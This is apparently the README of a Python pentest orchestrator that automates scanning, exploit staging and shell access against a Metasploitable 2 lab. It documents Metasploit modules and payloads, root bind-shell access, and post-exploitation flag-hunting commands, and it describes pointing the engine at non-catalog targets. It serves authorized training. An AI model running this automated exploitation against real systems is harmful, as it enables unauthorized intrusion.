# Metasploitable 2 Attack & Report Script v2

A three-phase pentest orchestrator for an **authorized** lab (Metasploitable 2).
You give it one IP; it scans, stages exploitation, and lets you connect - then
writes a full HTML report.

> ⚠️ **Authorized use only.** Run this only against machines you own or have
> written permission to test. The script asks for a `YES` confirmation before
> scanning.

## Quick start (Fedora)

```bash
# 1. Install nmap (the only hard requirement) + the optional phase-3 clients
sudo dnf install -y nmap samba-client postgresql mariadb nmap-ncat telnet ftp curl tigervnc

# 2. Run it against a target (Python 3 is already on Fedora Workstation)
cd MSF-Attack
python3 msf_attack.py <TARGET_IP> --phase3
```

That's everything needed to work. `smbmap` and `msfconsole` are extra and
optional - see [Requirements](#requirements). To use the `./run_attack.sh`
launcher instead, make it executable first: `chmod +x run_attack.sh`.

## The three phases (chained, in order)

1. **Phase 1 - Recon.** Runs `nmap -sV` + NSE scripts on the target, parses the
   XML, and matches every detected service/version against `vuln_db.json`. It
   also runs nmap's `vulners` script to map each service version to its known
   CVEs, so vulnerable services show up even when they aren't in the catalog
   (this is what makes it useful against non-Metasploitable targets; needs
   internet, disable with `--no-cve`). Produces a structured list of `findings`
   (saved to `findings.json`).
2. **Phase 2 - Staging.** For each finding it probes the port, exploits SMB null
   sessions (via `smbmap`/`smbclient`), and writes a ready-to-run msfconsole
   resource script (`exploit.rc`) with a reliable payload preconfigured.
3. **Phase 3 - Connect.** Reuses the same findings to connect to the services -
   from an interactive menu, or automatically with `--auto`, dropping you into
   the first access that works (the root bind shell on 1524 is tried first).

A single `findings` object flows through **phase 1 → phase 2 → phase 3**.

Findings come from what nmap **actually sees**, not a fixed table - so the tool
reflects the live target.

## Design - a generic engine + a swappable catalog

The distinguishing idea of this tool is that **`msf_attack.py` carries no
vulnerability knowledge of its own.** Every port, match regex, severity,
Metasploit module, payload and connection client lives in `vuln_db.json`. The
`.py` is a generic scan → match → stage → connect *engine*; the `.json` is the
*catalog* it reads. Nothing about vsftpd, Samba, Tomcat, etc. is hardcoded in
the code.

Consequences:

- **Extend without touching code.** Add a service by adding a JSON entry - no
  Python edits, no redeploy.
- **Retarget the engine.** Point `--db other_catalog.json` at a different
  environment (not just Metasploitable) and the same engine drives it.
- **Auditable.** The entire attack surface the tool knows about is one readable
  data file, reviewable at a glance.

### Catalog schema (`vuln_db.json`)

Keyed by port; each port has a `service`, `versions`, and a list of `findings`:

```jsonc
"445": {
  "service": "Samba",
  "versions": ["Samba smbd 3.0.20"],
  "findings": [
    {
      "name": "Samba usermap_script Command Execution",
      "match": "samba\\s*3\\.0\\.2\\d",   // regex vs the live nmap banner
      "severity": "High",                  // High | Medium | Low | Info
      "action": "msf",                     // msf | smb | connect | probe | note
      "module": "exploit/multi/samba/usermap_script",
      "payload": "cmd/unix/bind_perl",     // staged into exploit.rc
      "opts": {},                          // extra 'set K V' lines for msf
      "command": "..."                     // cheat-sheet line for the report
    }
  ]
}
```

- `action: connect` entries add a `client` argv template (and optional `env`)
  used by phase 3, e.g. `["mysql", "-h", "{target}", "-u", "root"]`.
- Placeholders `{target}`, `{lhost}`, `{user}`, `{port}` are filled at runtime.

## Requirements

- **Python 3.9+**
- **nmap** - required
- Optional clients used in phase 3 if present (otherwise the command is just
  shown): `smbclient`, `smbmap`, `mysql`, `psql`, `ftp`, `telnet`, `nc`,
  `curl`, `vncviewer`, `rlogin`, `msfconsole`.

```bash
# Fedora (dnf)
sudo dnf install -y nmap samba-client postgresql mariadb nmap-ncat telnet ftp curl tigervnc

# smbmap isn't packaged for Fedora - install it per-user with pipx:
sudo dnf install -y pipx && pipx install smbmap
# (smbclient from samba-client also covers SMB, so smbmap is optional)

# Metasploit (msfconsole) is NOT in Fedora's repos. Only needed for the 'msf'
# actions. Install the official package if you want them:
#   curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > /tmp/msfinstall
#   chmod +x /tmp/msfinstall && sudo /tmp/msfinstall
# Without it, msf findings still generate exploit.rc + show the command; run it
# on any box that has msfconsole (e.g. a Kali VM).
```

Debian/Kali equivalent: `sudo apt install nmap smbclient smbmap postgresql-client default-mysql-client ftp netcat-traditional curl`.

Only **nmap** is required. Every other tool is optional - if a client is
missing, phase 3 just prints the command instead of launching it.

## Usage

```bash
python3 msf_attack.py <target_ip> [options]
```

On Windows: `run_attack.bat`, or `py msf_attack.py <target_ip>`.

### Options

| Option | Role |
|--------|------|
| `--lhost <ip>` | Local IP for reverse payloads in `exploit.rc` (default: auto-detect) |
| `--user <name>` | Username used in connection commands (default: `user`) |
| `--out <file>` | HTML report output (default: `report.html`) |
| `--ports <spec>` | Ports to scan (default: the Metasploitable surface) |
| `--db <file>` | Vulnerability catalog to load (default: `vuln_db.json`) |
| `--no-cve` | Skip the generic `vulners` CVE lookup (use offline, or for a faster scan) |
| `--timeout <s>` | Per-command timeout (default: 300) |
| `--phase1-only` | Stop after enumeration (scan only) |
| `--phase3` | After phases 1–2, open the connection menu |
| `--auto` | Phase 3 automatic: first access that works |
| `--load <dir\|findings.json>` | Replay phase 3 on a previous run, without rescanning |
| `--yes` | Skip the `YES` confirmation |
| `--dry-run` | Print the commands without executing anything |

## Examples

```bash
# Full run: scan -> stage -> interactive connect menu
python3 msf_attack.py 192.168.56.101 --phase3

# Scan only, write the report, touch nothing
python3 msf_attack.py 192.168.56.101 --phase1-only --yes

# Automatic foothold (root bind shell / SMB / service logins)
python3 msf_attack.py 192.168.56.101 --auto

# See exactly what would run, no execution
python3 msf_attack.py 192.168.56.101 --dry-run

# Reconnect later without rescanning
python3 msf_attack.py --load lab-YYYYMMDD-HHMMSS --auto
```

## Running it in class (teacher-provided target)

1. **Find the target's IP.** On the lab network:
   ```bash
   ip a                                   # see your own subnet
   nmap -sn 192.168.x.0/24                # list live hosts
   ```
2. **Scan all ports**, not just the Metasploitable defaults - you don't know
   what the box runs:
   ```bash
   python3 msf_attack.py <TARGET_IP> --ports 1-65535 --phase1-only
   xdg-open report.html
   ```
   The report's **"Open services"** table lists *every* open port nmap finds,
   even services not in the catalog - that's your recon. The **"Findings"**
   table only fills in for services the catalog recognises.
3. **Try for access**, then hunt the flag once you land a shell:
   ```bash
   python3 msf_attack.py <TARGET_IP> --ports 1-65535 --auto
   # in the shell you get:
   id
   find / -iname '*flag*' 2>/dev/null
   cat /root/flag* /home/*/flag* 2>/dev/null
   ```

> If the target isn't Metasploitable 2, you still get two things: the
> open-services table (full recon), and the `vulners` CVE lookup, which flags
> known CVEs for whatever versions the box runs. For automated *exploitation* of
> a non-catalog service, add an entry for it in `vuln_db.json` (see the schema
> above) - no code changes needed.

## Output

Each run creates `./lab-YYYYMMDD-HHMMSS/`:

- `report.html` - readable report (services, findings, phase 2 results)
- `findings.json` - structured data (reloadable with `--load`)
- `nmap.xml` - raw nmap output
- `exploit.rc` - resource script: `msfconsole -q -r exploit.rc`

The report is also written to `--out` (default `report.html`) in the project root.

## Files

- `msf_attack.py` - the 3-phase orchestrator
- `vuln_db.json` - vulnerability catalog (port → match regex → action/module/client)
- `run_attack.sh` / `run_attack.bat` - convenience launchers

## Vulnerabilities covered

vsftpd 2.3.4 backdoor · Samba `usermap_script` · SMB null session · UnrealIRCd
3.2.8.1 backdoor (6667) · distccd RCE (3632) · Java RMI · Tomcat Manager
(8180) · MySQL/PostgreSQL default creds · VNC weak password · root bind shell
(1524) · r-services trust abuse · NFS/RPC · SMTP VRFY - and more.
